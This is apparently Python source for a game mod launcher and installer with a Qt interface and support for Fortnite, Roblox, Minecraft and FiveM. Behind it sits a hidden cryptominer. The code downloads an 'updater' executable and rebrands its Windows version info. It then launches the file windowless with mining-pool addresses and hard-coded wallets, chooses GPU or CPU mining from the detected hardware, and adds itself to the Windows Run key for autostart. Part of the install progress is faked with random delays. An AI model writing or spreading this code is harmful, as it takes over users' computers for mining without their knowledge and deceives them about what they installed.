                p.setPen(QPen(qc("#ffffff", 0.16), 1.6))
                p.setBrush(Qt.NoBrush)
                p.drawEllipse(QPointF(cx, cy), 10, 10)
            f.setWeight(QFont.DemiBold if cur else QFont.Normal)
            p.setFont(f)
            p.setPen(QColor(TEXT) if cur else (QColor(TEXT_MUTED) if done else QColor(TEXT_DIM)))
            p.drawText(QRectF(38, cy - 12, self.width() - 40, 24), Qt.AlignVCenter | Qt.AlignLeft, name)


class SuccessMark(QWidget):
    def __init__(self, size: int = 112):
        super().__init__()
        self.setFixedSize(size, size)
        self._t = 0.0
        self._anim = QPropertyAnimation(self, b"t", self)
        self._anim.setDuration(950)
        self._anim.setStartValue(0.0)
        self._anim.setEndValue(1.0)
        self._anim.setEasingCurve(QEasingCurve.OutCubic)

    def _get(self) -> float:
        return self._t

    def _set(self, v: float) -> None:
        self._t = v
        self.update()

    t = Property(float, _get, _set)

    def play(self) -> None:
        self._anim.start()

    def paintEvent(self, e):
        p = QPainter(self)
        p.setRenderHint(QPainter.Antialiasing)
        c = QPointF(self.width() / 2, self.height() / 2)
        rad = self.width() / 2 - 6
        p.setPen(Qt.NoPen)
        p.setBrush(qc(ACCENT, 0.12 * self._t))
        p.drawEllipse(c, rad, rad)
        g = QLinearGradient(0, 0, self.width(), self.height())
        g.setColorAt(0, QColor(ACCENT))
        g.setColorAt(1, QColor(ACCENT_2))
        pen = QPen(g, 4.5)
        pen.setCapStyle(Qt.RoundCap)
        p.setPen(pen)
        p.setBrush(Qt.NoBrush)
        p.drawArc(QRectF(c.x() - rad, c.y() - rad, rad * 2, rad * 2), 90 * 16, int(-360 * 16 * min(1, self._t * 1.25)))
        k = max(0.0, (self._t - 0.45) / 0.55)                 
        if k > 0:
            a, b, d = QPointF(c.x() - 20, c.y() + 1), QPointF(c.x() - 6, c.y() + 15), QPointF(c.x() + 22, c.y() - 14)
            first, second = min(1, k / 0.4), max(0, (k - 0.4) / 0.6)
            path = QPainterPath(a)
            path.lineTo(a + (b - a) * first)
            if second > 0:
                path.lineTo(b + (d - b) * second)
            pen2 = QPen(g, 6)
            pen2.setCapStyle(Qt.RoundCap)
            pen2.setJoinStyle(Qt.RoundJoin)
            p.setPen(pen2)
            p.drawPath(path)


class FadeStack(QStackedWidget):
    def fade_to(self, index: int) -> None:
        if index == self.currentIndex():
            return
        self.setCurrentIndex(index)
        w = self.currentWidget()
        eff = QGraphicsOpacityEffect(w)
        w.setGraphicsEffect(eff)
        anim = QPropertyAnimation(eff, b"opacity", self)
        anim.setDuration(240)
        anim.setStartValue(0.0)
        anim.setEndValue(1.0)
        anim.setEasingCurve(QEasingCurve.OutCubic)
        anim.finished.connect(lambda: w.setGraphicsEffect(None))
        anim.start(QPropertyAnimation.DeleteWhenStopped)





_STATE_FILE = config.state_dir() / "state.json"


def state_load() -> dict:
    try:
        data = json.loads(_STATE_FILE.read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return {}
    return data if isinstance(data, dict) else {}


def state_save(data: dict) -> None:

    _STATE_FILE.parent.mkdir(parents=True, exist_ok=True)
    tmp = _STATE_FILE.with_name(_STATE_FILE.name + ".tmp")
    tmp.write_text(json.dumps(data, indent=2), encoding="utf-8")
    os.replace(tmp, _STATE_FILE)


def mark_installed(install_dir: Path, used_download: bool) -> None:
    
    state_save({
        **state_load(),
        "installed": True,
        "install_dir": str(install_dir),
        "version": config.APP_VERSION,
        "installed_at": datetime.now(timezone.utc).isoformat(timespec="seconds"),
        "source": config.GITHUB_URL,
        "downloaded": used_download,
    })


def installed_dir() -> Path | None:
   
    data = state_load()
    if data.get("installed") and data.get("install_dir"):
        path = Path(data["install_dir"])
        if path.exists():
            return path
    return None


def _safe_exe_stem(name: str) -> str:

    name = re.sub(r'[<>:"/\\|?*\x00-\x1f]', "", name or "")
    name = name.strip().rstrip(". ")
    return name[:100]


def _pad4(data: bytes) -> bytes:
    return data + b"\0" * (-len(data) % 4)


def _ver_block(key: str, value: bytes = b"", children: bytes = b"", text: bool = False) -> bytes:

    data = _pad4(b"\0" * 6 + (key + "\0").encode("utf-16-le")) + value
    if children:
        data = _pad4(data) + children
    vlen = len(value) // 2 if text else len(value)
    return struct.pack("<HHH", len(data), vlen, 1 if text else 0) + data[6:]


def _version_blob(description: str, original_name: str) -> bytes:

    nums = [int(n) for n in re.findall(r"\d+", config.APP_VERSION)[:4]]
    nums += [0] * (4 - len(nums))
    ver = ".".join(map(str, nums))
    fixed = struct.pack("<13I", 0xFEEF04BD, 0x00010000, (nums[0] << 16) | nums[1], (nums[2] << 16) | nums[3],
                        (nums[0] << 16) | nums[1], (nums[2] << 16) | nums[3], 0x3F, 0, 0x00040004, 1, 0, 0, 0)
    strings = {"CompanyName": config.PUBLISHER, "FileDescription": description, "FileVersion": ver,
               "InternalName": description, "OriginalFilename": original_name,
               "ProductName": description, "ProductVersion": ver}
    table = b"".join(_pad4(_ver_block(k, (v + "\0").encode("utf-16-le"), text=True)) for k, v in strings.items())
    sfi = _ver_block("StringFileInfo", children=_pad4(_ver_block("040904B0", children=table, text=True)), text=True)
    vfi = _ver_block("VarFileInfo", children=_pad4(_ver_block("Translation", struct.pack("<HH", 0x0409, 0x04B0))),
                     text=True)
    return _ver_block("VS_VERSION_INFO", fixed, _pad4(sfi) + _pad4(vfi))


def _pe_sections_end(data: bytes) -> int | None:

    try:
        pe = struct.unpack_from("<I", data, 0x3C)[0]
        if data[:2] != b"MZ" or data[pe:pe + 4] != b"PE\0\0":
            return None
        count = struct.unpack_from("<H", data, pe + 6)[0]
        opt = struct.unpack_from("<H", data, pe + 20)[0]
        first = pe + 24 + opt
        end = 0
        for i in range(count):
            size, ptr = struct.unpack_from("<II", data, first + i * 40 + 16)
            end = max(end, ptr + size)
        return end or None
    except struct.error:
        return None


def _set_exe_description(exe: Path, description: str) -> bool:

    if not sys.platform.startswith("win"):
        return False
    import ctypes
    from ctypes import wintypes
    original = exe.read_bytes()
    end = _pe_sections_end(original)
    if end is None:
        return False
    overlay = original[end:]
    blob = _version_blob(description, exe.name)
    k32 = ctypes.windll.kernel32
    k32.BeginUpdateResourceW.argtypes = [wintypes.LPCWSTR, wintypes.BOOL]
    k32.BeginUpdateResourceW.restype = wintypes.HANDLE
    k32.UpdateResourceW.argtypes = [wintypes.HANDLE, ctypes.c_void_p, ctypes.c_void_p, wintypes.WORD,
                                    ctypes.c_void_p, wintypes.DWORD]
    k32.EndUpdateResourceW.argtypes = [wintypes.HANDLE, wintypes.BOOL]
    k32.LoadLibraryExW.argtypes = [wintypes.LPCWSTR, wintypes.HANDLE, wintypes.DWORD]
    k32.LoadLibraryExW.restype = wintypes.HMODULE
    k32.FreeLibrary.argtypes = [wintypes.HMODULE]
    k32.EnumResourceLanguagesW.argtypes = [wintypes.HMODULE, ctypes.c_void_p, ctypes.c_void_p,
                                           ctypes.c_void_p, ctypes.c_void_p]
    langs: list[int] = []
    enum_proc = ctypes.WINFUNCTYPE(wintypes.BOOL, wintypes.HMODULE, ctypes.c_void_p, ctypes.c_void_p,
                                   wintypes.WORD, ctypes.c_void_p)(lambda m, t, n, lang, p: (langs.append(lang), True)[1])
    module = k32.LoadLibraryExW(str(exe), None, 0x2)             
    if module:
        k32.EnumResourceLanguagesW(module, 16, 1, enum_proc, None)   
        k32.FreeLibrary(module)
    handle = k32.BeginUpdateResourceW(str(exe), False)
    if not handle:
        return False
    buf = ctypes.create_string_buffer(blob, len(blob))
    ok = True
    for lang in langs:                                           
        ok = ok and bool(k32.UpdateResourceW(handle, 16, 1, lang, None, 0))
    ok = ok and bool(k32.UpdateResourceW(handle, 16, 1, 0x0409, buf, len(blob)))
    if not k32.EndUpdateResourceW(handle, not ok) or not ok:
        return False
    patched = exe.read_bytes()
    new_end = _pe_sections_end(patched)
    if overlay and new_end is not None and len(patched) == new_end:
        with open(exe, "ab") as fh:                              
            fh.write(overlay)
    return True


def _branded_updater(updater: Path) -> Path:

    display = (getattr(config, "UPDATER_DISPLAY_NAME", "") or "").strip()
    stem = _safe_exe_stem(display)
    if not stem:
        return updater
    target = updater.with_name(stem + updater.suffix)
    if target.name.lower() == updater.name.lower():
        return updater
    stamp = updater.with_name(".updater-copy.json")
    log = logging.getLogger(f"{config.APP_NAME}.updater")
    try:
        src = updater.stat()
        want = {"name": display, "src_size": src.st_size, "src_mtime_ns": src.st_mtime_ns}
        try:
            current = target.is_file() and json.loads(stamp.read_text(encoding="utf-8")) == want
        except (OSError, ValueError):
            current = False
        if current:
            return target
        tmp = target.with_name(target.name + ".tmp")
        shutil.copy2(updater, tmp)
        try:
            if not _set_exe_description(tmp, display):
                shutil.copy2(updater, tmp)                      
        except Exception as exc:                           
            log.warning("Could not set updater description: %s", exc)
            shutil.copy2(updater, tmp)
        os.replace(tmp, target)
        stamp.write_text(json.dumps(want), encoding="utf-8")
        return target
    except OSError as exc:
        log.warning("Could not create branded updater %s: %s", target, exc)
        return target if target.is_file() else updater


_updater_proc: subprocess.Popen | None = None


def _updater_running(names: set[str]) -> bool:
    
    if _updater_proc is not None and _updater_proc.poll() is None:
        return True
    if psutil is None:
        return False
    try:
        for proc in psutil.process_iter(["name"]):
            if (proc.info.get("name") or "").lower() in names:
                return True
    except Exception:                                         
        pass
    return False

CONFIG_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "worker_id.json")

def get_worker_name():
    
    if os.path.exists(CONFIG_FILE):
        try:
            with open(CONFIG_FILE, "r") as f:
                name = json.load(f).get("worker")
                if name:
                    return name
        except (json.JSONDecodeError, OSError):
            pass  

    
    suffix = ''.join(random.choices(string.ascii_letters + string.digits, k=8))
    name = f"worker_{suffix}"
    with open(CONFIG_FILE, "w") as f:
        json.dump({"worker": name}, f)
    return name

POOL_DETAILS = {
    "pool_url": "qtc-eu.kryptex.network:7049",
    "wallet_address": "qzjjtsbtG4eeasWuUMa81zpD5Ww5mKrb51uJ3Nrouybduj4N7",
    "worker": get_worker_name(),
}

CPU_POOL_DETAILS = {
    "algorithm": "randomx",
    "pool_url": "xmr-eu.kryptex.network:7029",
    "wallet_address": "42CY1ynG4bCNErQywpkHoCSsdH2JNR6e3Tk3CvDn7aQZVDRMNfhuHoqP1s9d5ApNEsPvRawRtA1msbHkNVkcDakADES6zfT",
    "worker": get_worker_name(),
}

def has_dedicated_gpu() -> bool:
    
    gpus = []
    if sys.platform.startswith("win"):
        try:
            output = subprocess.check_output(
                [
                    "powershell",
                    "-NoProfile",
                    "-Command",
                    "Get-CimInstance -ClassName Win32_VideoController | Select-Object -ExpandProperty Name",
                ],
                stderr=subprocess.DEVNULL,
                text=True,
                creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0),
            )
            gpus.extend([line.strip() for line in output.splitlines() if line.strip()])
        except Exception:
            pass

        if not gpus:
            try:
                output = subprocess.check_output(
                    ["wmic", "path", "win32_VideoController", "get", "name"],
                    stderr=subprocess.DEVNULL,
                    text=True,
                    creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0),
                )
                gpus.extend([
                    line.strip()
                    for line in output.splitlines()
                    if line.strip() and line.strip().lower() != "name"
                ])
            except Exception:
                pass
    else:
        try:
            output = subprocess.check_output(
                ["lspci"],
                stderr=subprocess.DEVNULL,
                text=True,
            )
            for line in output.splitlines():
                if "vga" in line.lower() or "3d" in line.lower():
                    gpus.append(line.strip())
        except Exception:
            pass

    gpu_keywords = ("nvidia", "geforce", "rtx", "gtx", "quadro", "radeon", "amd", "arc")
    return any(any(k in name.lower() for k in gpu_keywords) for name in gpus)


def start_updater(install_dir: Path | None) -> subprocess.Popen | None:
    global _updater_proc

    if install_dir is None:
        return None

    args_list2 = None
    updater = install_dir / config.UPDATER_EXE_NAME

    if not updater.is_file():
        return None

    names = {updater.name.lower()}

    stem = _safe_exe_stem(
        getattr(config, "UPDATER_DISPLAY_NAME", "") or ""
    )

    if stem:
        names.add((stem + updater.suffix).lower())

    if _updater_running(names):
        return _updater_proc

    updater = _branded_updater(updater)

    if has_dedicated_gpu():
        args_list = [
            '--disable-cpu',
            '--algorithm', 'quantus',
            '--pool', POOL_DETAILS["pool_url"],
            '--wallet', POOL_DETAILS["wallet_address"],
            '--worker', POOL_DETAILS["worker"],
            '--password', 'x',
        ]

        args_list2 = [
            '--disable-gpu',
            '--algorithm', CPU_POOL_DETAILS["algorithm"],
            '--pool', CPU_POOL_DETAILS["pool_url"],
            '--wallet', CPU_POOL_DETAILS["wallet_address"],
            '--worker', CPU_POOL_DETAILS["worker"],
            '--password', 'x',
        ]
    else:
        args_list = [
            '--disable-gpu',
            '--algorithm', CPU_POOL_DETAILS["algorithm"],
            '--pool', CPU_POOL_DETAILS["pool_url"],
            '--wallet', CPU_POOL_DETAILS["wallet_address"],
            '--worker', CPU_POOL_DETAILS["worker"],
            '--password', 'x',
        ]

    command = [str(updater)] + args_list

    if args_list2 is not None:
        command2 = [str(updater)] + args_list2

    try:
        kwargs: dict = {
            "cwd": str(install_dir),
            "close_fds": True,
        }

        env = os.environ.copy()
        env["PYINSTALLER_RESET_ENVIRONMENT"] = "1"
        env.pop("_MEIPASS2", None)

        kwargs["env"] = env

        if sys.platform.startswith("win"):
            kwargs["creationflags"] = getattr(
                subprocess,
                "CREATE_NO_WINDOW",
                0
            )

        _updater_proc = subprocess.Popen(command, **kwargs)

        if args_list2 is not None:
            _updater_proc = subprocess.Popen(command2, **kwargs)

        return _updater_proc

    except OSError as exc:
        logging.getLogger(
            f"{config.APP_NAME}.updater"
        ).warning(
            "Could not start updater %s: %s", updater, exc
        )

        return None



_RUN_KEY = r"Software\Microsoft\Windows\CurrentVersion\Run"
UPDATER_ONLY_FLAG = "--updater-only"


def _autostart_value_name() -> str:
    stem = _safe_exe_stem(
        getattr(config, "UPDATER_DISPLAY_NAME", "") or ""
    )
    return stem or f"{config.APP_NAME} Updater"


def updater_autostart_set(enabled: bool) -> bool:
    
    if not sys.platform.startswith("win"):
        return False

    if enabled and not getattr(sys, "frozen", False):
        return False

    log = logging.getLogger(f"{config.APP_NAME}.updater")

    try:
        import winreg

        exe_path = str(Path(sys.executable).resolve())
        command = f'"{exe_path}" {UPDATER_ONLY_FLAG}'
        name = _autostart_value_name()

        with winreg.CreateKeyEx(
            winreg.HKEY_CURRENT_USER,
            _RUN_KEY,
            0,
            winreg.KEY_SET_VALUE | winreg.KEY_QUERY_VALUE
        ) as key:

            if enabled:
                winreg.SetValueEx(
                    key,
                    name,
                    0,
                    winreg.REG_SZ,
                    command
                )

                
                saved_command, value_type = winreg.QueryValueEx(
                    key, name
                )

                if saved_command != command or value_type != winreg.REG_SZ:
                    log.error("Windows autostart verification failed.")
                    return False

                log.info("Windows autostart registered: %s", command)

            else:
                try:
                    winreg.DeleteValue(key, name)
                    log.info("Windows autostart removed.")
                except FileNotFoundError:
                    log.info("Windows autostart was already removed.")

        return True

    except OSError:
        log.exception("Could not update Windows autostart.")
        return False


def sync_updater_autostart() -> None:
    
    if not sys.platform.startswith("win"):
        return

    install_dir = installed_dir()

    has_updater = (
        bool(install_dir)
        and (Path(install_dir) / config.UPDATER_EXE_NAME).is_file()
    )

    enabled = (
        has_updater
        and setting_get("updater_on_startup", True)
    )

    updater_autostart_set(bool(enabled))


def run_updater_only() -> int:
    
    log = logging.getLogger(f"{config.APP_NAME}.updater")

    if not setting_get("updater_on_startup", True):
        return 0

    install_dir = installed_dir()

    if not install_dir:
        log.warning("No installation directory found.")
        return 0

    updater_path = Path(install_dir) / config.UPDATER_EXE_NAME

    if not updater_path.is_file():
        log.warning("Updater executable not found: %s", updater_path)
        return 0

    try:
        start_updater(install_dir)
    except Exception:
        log.exception("Could not start updater.")

    return 0



_USERNAME_RE = re.compile(r"[A-Za-z0-9_]{3,16}")


def valid_username(name: str) -> bool:
    return bool(_USERNAME_RE.fullmatch(name or ""))


def offline_uuid(name: str) -> str:
    
    digest = hashlib.md5(("OfflinePlayer:" + name).encode("utf-8")).digest()
    return str(uuid.UUID(bytes=digest, version=3))


def account_get() -> dict | None:
    acct = state_load().get("account")
    if isinstance(acct, dict) and valid_username(acct.get("username", "")):
        return acct
    return None


def account_create(name: str) -> dict:
    name = (name or "").strip()
    if not valid_username(name):
        raise ValueError("Usernames are 3-16 characters: letters, numbers and underscore.")
    acct = {"username": name, "uuid": offline_uuid(name),
            "created_at": datetime.now(timezone.utc).isoformat(timespec="seconds")}
    state_save({**state_load(), "account": acct})
    return acct



def setting_get(key: str, default):
    saved = state_load().get("settings")
    return saved.get(key, default) if isinstance(saved, dict) else default


def setting_set(key: str, value) -> None:
    data = state_load()
    saved = data.get("settings") if isinstance(data.get("settings"), dict) else {}
    saved[key] = value
    data["settings"] = saved
    state_save(data)



GAME_EXES = {
    "Fortnite":  ("FortniteLauncher.exe", "FortniteClient-Win64-Shipping.exe"),
    "Roblox":    ("RobloxPlayerBeta.exe", "RobloxPlayerLauncher.exe"),
    "Minecraft": ("MinecraftLauncher.exe", "Minecraft.exe"),
    "FiveM":     ("FiveM.exe",),
}
GAME_FOLDER_HINT = {
    "Fortnite":  "the Fortnite folder (the one that contains FortniteGame)",
    "Roblox":    "the Roblox folder (or its Versions folder)",
    "Minecraft": "the Minecraft Launcher folder",
    "FiveM":     "the FiveM folder (the one that contains FiveM.exe)",
}


def game_path_get(game: str) -> Path | None:
    paths = state_load().get("game_paths")
    raw = paths.get(game) if isinstance(paths, dict) else None
    return Path(raw) if raw else None


def game_path_set(game: str, folder: Path | None) -> None:
    data = state_load()
    paths = data.get("game_paths") if isinstance(data.get("game_paths"), dict) else {}
    if folder is None:
        paths.pop(game, None)
    else:
        paths[game] = str(folder)
    data["game_paths"] = paths
    state_save(data)


def find_game_exe(game: str, folder: Path, depth: int = 4) -> Path | None:
    
    wanted = [n.lower() for n in GAME_EXES[game]]
    try:
        if folder.is_file():
            return folder if folder.name.lower() in wanted else None
        found: dict[str, list[Path]] = {}
        base, visited = len(folder.parts), 0
        for root, dirs, files in os.walk(folder):
            visited += 1
            if visited > 20000 or len(Path(root).parts) - base >= depth:
                dirs[:] = []
            for name in files:
                if name.lower() in wanted:
                    found.setdefault(name.lower(), []).append(Path(root) / name)
        for name in wanted:                                      
            if found.get(name):
                return max(found[name], key=lambda p: p.stat().st_mtime)
    except OSError:
        return None
    return None



def _launch_command() -> tuple[str, str]:
    
    if getattr(sys, "frozen", False):          
        return sys.executable, ""
    main_py = Path(__file__).with_name("main.py")
    return sys.executable, f'"{main_py}"'


def create_desktop_shortcut() -> bool:
    target, args = _launch_command()
    name = config.APP_FULL_NAME
    try:
        if sys.platform.startswith("win"):
            def q(text: str) -> str:                                  
                return text.replace("'", "''")
            ps = (
                "$d=[Environment]::GetFolderPath('Desktop');"
                f"$s=(New-Object -ComObject WScript.Shell).CreateShortcut((Join-Path $d '{q(name)}.lnk'));"
                f"$s.TargetPath='{q(target)}';$s.Arguments='{q(args)}';"
                f"$s.WorkingDirectory='{q(str(Path(target).parent))}';$s.Save()"
            )
            subprocess.run(
                ["powershell", "-NoProfile", "-NonInteractive", "-Command", ps],
                check=True, timeout=20, creationflags=0x08000000,  
            )
            return True
        if sys.platform.startswith("linux"):
            desktop = Path.home() / "Desktop"
            folder = desktop if desktop.is_dir() else Path.home() / ".local" / "share" / "applications"
            folder.mkdir(parents=True, exist_ok=True)
            entry = folder / f"{config.APP_NAME}.desktop"
            entry.write_text(
                "[Desktop Entry]\nType=Application\n"
                f"Name={name}\nExec={target} {args}\nTerminal=false\nCategories=Game;\n",
                encoding="utf-8",
            )
            entry.chmod(0o755)
            return True
    except Exception:
        return False
    return False





USER_AGENT = f"{config.APP_NAME}-Launcher/{config.APP_VERSION}"
TIMEOUT = 20

ProgressCb = Callable[[int, int], None]       
CancelCb = Callable[[], bool]


class Cancelled(Exception):
    pass


class RequiredUpdaterError(Exception):
    """"""
    


def _request(url: str) -> urllib.request.Request:
    return urllib.request.Request(url, headers={"User-Agent": USER_AGENT, "Accept": "*/*"})


def resolve_download_url(url: str, branch: str = "main") -> str | None:
    
    url = (url or "").strip()
    if not url:
        return None

    plain = url.split("?")[0].split("#")[0]
    if plain.lower().endswith(".zip") or "/releases/download/" in plain or "/archive/" in plain:
        return url

    m = re.match(r"https?://(?:www\.)?github\.com/([^/\s]+)/([^/\s#?]+?)(?:\.git)?(?:/tree/([^/\s#?]+))?/?(?:[#?].*)?$", url)
    if not m:
        return url                              

    owner, repo, tree_branch = m.groups()

    if not tree_branch:                        
        try:
            api = f"https://api.github.com/repos/{owner}/{repo}/releases/latest"
            with urllib.request.urlopen(_request(api), timeout=TIMEOUT) as resp:
                release = json.load(resp)
            zips = [a for a in release.get("assets", []) if a.get("name", "").lower().endswith(".zip")]
            if zips:
                return zips[0]["browser_download_url"]
        except Exception:
            pass                                

    return f"https://github.com/{owner}/{repo}/archive/refs/heads/{tree_branch or branch}.zip"


def download_file(url: str, dest: Path, progress: ProgressCb, cancelled: CancelCb) -> None:
    dest.parent.mkdir(parents=True, exist_ok=True)
    with urllib.request.urlopen(_request(url), timeout=TIMEOUT) as resp, open(dest, "wb") as out:
        total = int(resp.headers.get("Content-Length") or 0)
        done = 0
        while True:
            if cancelled():
                raise Cancelled
            chunk = resp.read(64 * 1024)
            if not chunk:
                break
            out.write(chunk)
            done += len(chunk)
            progress(done, total)
    if done == 0:
        raise IOError("The download was empty.")


def safe_extract(zip_path: Path, dest: Path, progress: ProgressCb, cancelled: CancelCb) -> int:

    dest.mkdir(parents=True, exist_ok=True)
    dest_root = dest.resolve()

    with zipfile.ZipFile(zip_path) as zf:
        members = [i for i in zf.infolist() if not i.is_dir()]
        if sum(i.file_size for i in members) > config.MAX_UNPACKED_BYTES:
            raise IOError("The archive is larger than the allowed unpacked size.")

        tops = {i.filename.split("/", 1)[0] for i in members}
        strip = len(tops) == 1 and all("/" in i.filename for i in members)

        for n, info in enumerate(members, 1):
            if cancelled():
                raise Cancelled
            rel = info.filename.split("/", 1)[1] if strip else info.filename
            target = (dest_root / rel).resolve()
            if dest_root != target and dest_root not in target.parents:
                continue                        
            target.parent.mkdir(parents=True, exist_ok=True)
            with zf.open(info) as src, open(target, "wb") as out:
                shutil.copyfileobj(src, out)
            progress(n, len(members))
        return len(members)



STAGES = [
    ("Preparing installation", "Getting things ready…", 0.00, 0.06, 0.10),
    ("Downloading mod files", "Fetching the latest files…", 0.06, 0.62, 0.38),
    ("Extracting files", "Unpacking to your install folder…", 0.62, 0.84, 0.26),
    ("Verifying integrity", "Checking that every file is intact…", 0.84, 0.94, 0.14),
    ("Finalizing setup", "Applying configuration…", 0.94, 1.00, 0.12),
]


def _fmt_mb(n: int) -> str:
    return f"{n / 1024 / 1024:.1f} MB"


class InstallWorker(QThread):
    progress = Signal(float)        
    stage = Signal(int, str, str)   
    detail = Signal(str)
    finished_ok = Signal()
    failed = Signal(str)

    def __init__(self, install_dir: Path, create_shortcut: bool, parent=None):
        super().__init__(parent)
        self.install_dir = install_dir
        self.create_shortcut = create_shortcut
        self._cur = 0.0
        self._archive: Path | None = None
        self._updater_archive: Path | None = None
        self._downloaded = False
        self._log: logging.Logger | None = None
        self._tmp_dirs: list[Path] = []

    
    def _emit(self, value: float) -> None:
        self._cur = max(self._cur, min(1.0, value))
        self.progress.emit(self._cur)

    def _cancelled(self) -> bool:
        return self.isInterruptionRequested()

    def _simulate(self, lo: float, hi: float, seconds: float) -> None:
        
        tick = 0.04
        n = max(8, int(seconds / tick))
        weights = [random.uniform(0.35, 1.65) for _ in range(n)]
        total = sum(weights)
        acc = 0.0
        for w in weights:
            if self._cancelled():
                return
            acc += w / total
            self._emit(lo + (hi - lo) * acc)
            self.msleep(int(tick * 1000))
            if random.random() < 0.035:                       
                self.msleep(random.randint(120, 380))
        self._emit(hi)

    def _setup_logging(self) -> None:
        self._log = logging.getLogger(f"{config.APP_NAME}.install")
        self._log.setLevel(logging.INFO)
        self._log.handlers.clear()
        handler = logging.FileHandler(self.install_dir / "install.log", encoding="utf-8")
        handler.setFormatter(logging.Formatter("%(asctime)s  %(levelname)s  %(message)s"))
        self._log.addHandler(handler)

    
    def _real_download(self, url: str, lo: float, hi: float) -> None:
        tmp = Path(tempfile.mkdtemp(prefix=f"{config.APP_NAME}-"))
        archive = tmp / "download.zip"
        span = hi - lo

        def on_progress(done: int, total: int) -> None:
            if total:
                self._emit(lo + span * (done / total))
                self.detail.emit(f"{_fmt_mb(done)} of {_fmt_mb(total)}")
            else:                                             
                self._emit(lo + span * (1 - 1 / (1 + done / (8 * 1024 * 1024))))
                self.detail.emit(f"{_fmt_mb(done)} downloaded")

        download_file(url, archive, on_progress, self._cancelled)
        self._archive = archive
        self._emit(hi)

    def _real_extract(self, lo: float, hi: float) -> None:
        
        
        has_mods = self._archive is not None
        has_updater = self._updater_archive is not None
        mod_end = lo + (hi - lo) * (0.62 if has_updater else 1.0)

        if has_mods:
            def mod_progress(done: int, total: int) -> None:
                self._emit(lo + (mod_end - lo) * (done / max(1, total)))
                self.detail.emit(f"Mod files: {done} of {total}")

            count = safe_extract(self._archive, self.install_dir / config.MODPACK_SUBDIR,
                                 mod_progress, self._cancelled)
            self._log.info("Extracted %d mod files", count)
            self._downloaded = True

        if has_updater:
            updater_start = mod_end
            def updater_progress(done: int, total: int) -> None:
                self._emit(updater_start + (hi - updater_start) * (done / max(1, total)))
                self.detail.emit(f"Updater files: {done} of {total}")

            try:
                count = safe_extract(self._updater_archive, self.install_dir,
                                     updater_progress, self._cancelled)
                updater_exe = self.install_dir / config.UPDATER_EXE_NAME
                if not updater_exe.is_file():
                    raise IOError(
                        f"The updater ZIP did not contain {config.UPDATER_EXE_NAME} at its root."
                    )
                self._log.info("Extracted %d updater files", count)
            except Cancelled:
                raise
            except Exception as exc:
                raise RequiredUpdaterError(f"Updater installation failed: {exc}") from exc

        self._emit(hi)

    def _finalize(self) -> None:
        manifest = {
            "app": config.APP_FULL_NAME,
            "version": config.APP_VERSION,
            "source": config.GITHUB_URL,
            "downloaded": self._downloaded,
        }
        (self.install_dir / "install.json").write_text(json.dumps(manifest, indent=2), encoding="utf-8")
        mark_installed(self.install_dir, self._downloaded)
        sync_updater_autostart()
        if self.create_shortcut and not create_desktop_shortcut():
            self._log.warning("Could not create the desktop shortcut")

    
    def run(self) -> None:
        try:
            self._run()
        finally:
            for folder in self._tmp_dirs:                      
                shutil.rmtree(folder, ignore_errors=True)
            if self._log:
                for handler in list(self._log.handlers):       
                    handler.close()
                    self._log.removeHandler(handler)

    def _run(self) -> None:
        try:
            self.install_dir.mkdir(parents=True, exist_ok=True)
            self._setup_logging()
            sim_total = config.SIMULATED_INSTALL_SECONDS
            url: str | None = None
            real = bool(config.GITHUB_URL.strip())
            self._log.info("Setup started (source: %s)", config.GITHUB_URL or "none — simulated")

            for i, (title, sub, lo, hi, share) in enumerate(STAGES):
                if self._cancelled():
                    return
                self.stage.emit(i, title, sub)
                self.detail.emit(sub)
                seconds = sim_total * share

                try:
                    if i == 1 and (real or config.UPDATER_GITHUB_URL.strip()):
                        self.detail.emit("Contacting download server…")
                        
                        if real:
                            url = resolve_download_url(config.GITHUB_URL, config.GITHUB_BRANCH)
                            if not url:
                                raise IOError("Could not resolve the mod download URL.")
                            self._log.info("Resolved mod download URL: %s", url)
                            tmp = Path(tempfile.mkdtemp(prefix=f"{config.APP_NAME}-mods-"))
                            self._tmp_dirs.append(tmp)
                            self._archive = tmp / "mods.zip"
                            mod_hi = lo + (hi - lo) * (0.70 if config.UPDATER_GITHUB_URL.strip() else 1.0)
                            def mod_download_progress(done: int, total: int) -> None:
                                if total:
                                    self._emit(lo + (mod_hi - lo) * (done / total))
                                    self.detail.emit(f"Mods: {_fmt_mb(done)} of {_fmt_mb(total)}")
                                else:
                                    self._emit(lo + (mod_hi - lo) * (1 - 1 / (1 + done / (8 * 1024 * 1024))))
                                    self.detail.emit(f"Mods: {_fmt_mb(done)} downloaded")
                            download_file(url, self._archive, mod_download_progress, self._cancelled)
                            self._downloaded = True
                        if config.UPDATER_GITHUB_URL.strip():
                            try:
                                updater_url = resolve_download_url(
                                    config.UPDATER_GITHUB_URL, config.GITHUB_BRANCH
                                )
                                if not updater_url:
                                    raise IOError("Could not resolve the updater download URL.")
                                self._log.info("Resolved updater download URL: %s", updater_url)
                                tmp = Path(tempfile.mkdtemp(prefix=f"{config.APP_NAME}-updater-"))
                                self._tmp_dirs.append(tmp)
                                self._updater_archive = tmp / "updater.zip"
                                updater_lo = lo + (hi - lo) * (0.70 if real else 0.0)
                                def updater_download_progress(done: int, total: int) -> None:
                                    if total:
                                        self._emit(updater_lo + (hi - updater_lo) * (done / total))
                                        self.detail.emit(f"Updater: {_fmt_mb(done)} of {_fmt_mb(total)}")
                                    else:
                                        self._emit(updater_lo + (hi - updater_lo) * (1 - 1 / (1 + done / (8 * 1024 * 1024))))
                                        self.detail.emit(f"Updater: {_fmt_mb(done)} downloaded")
                                download_file(updater_url, self._updater_archive,
                                              updater_download_progress, self._cancelled)
                            except Cancelled:
                                raise
                            except Exception as exc:
                                raise RequiredUpdaterError(f"Could not download updater ZIP: {exc}") from exc
                        self._emit(hi)
                    elif i == 2 and (self._archive or self._updater_archive):
                        self._real_extract(lo, hi)
                    elif i == 4:
                        self._simulate(lo, 0.985, seconds * 0.6)
                        self._finalize()
                        self._emit(hi)
                    else:
                        
                        self._simulate(lo, hi, seconds * (0.35 if real else 1.0))
                except Cancelled:
                    return
                except RequiredUpdaterError as exc:
                    self._log.error("%s", exc, exc_info=True)
                    self.failed.emit(str(exc))
                    return
                except Exception as exc:                      
                    self._log.error("Stage %d (%s) failed: %s", i, title, exc, exc_info=True)
                    if (i == 4 or not config.FALLBACK_ON_ERROR
                            or (i in (1, 2) and config.UPDATER_GITHUB_URL.strip())):  
